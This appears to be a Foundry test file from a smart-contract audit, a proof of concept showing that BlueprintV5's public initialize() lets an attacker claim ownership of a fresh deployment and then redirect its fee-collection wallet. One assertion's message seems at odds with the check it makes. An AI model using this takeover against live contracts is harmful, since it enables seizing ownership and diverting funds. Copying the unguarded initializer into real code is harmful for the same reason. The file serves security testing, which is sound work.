// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import {BlueprintV5} from "../../src/BlueprintV5.sol";

contract Exploit_230_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Fresh deployment: initialize() is publicly callable before the legitimate initializer.
        BlueprintV5 fresh = new BlueprintV5();
        bytes memory initData = abi.encodeCall(BlueprintV5.initialize, ());
        bool ok = _bypass("attackerInitializeFreshProxy", address(fresh), initData);
        assertTrue(ok, "initialize bypass failed");
        assertTrue(fresh.owner() != address(this), "owner was not taken by attacker");

        // Explicit attacker demonstration: attacker becomes owner and can call onlyOwner setters.
        BlueprintV5 fresh2 = new BlueprintV5();
        address attacker = address(0xA77AC);
        vm.prank(attacker);
        fresh2.initialize();
        assertEq(fresh2.owner(), attacker, "attacker not owner");

        vm.prank(attacker);
        fresh2.setFeeCollectionWalletAddress(address(0xBEEF));
        assertEq(fresh2.feeCollectionWalletAddress(), address(0xBEEF), "onlyOwner setter failed");
    }
}

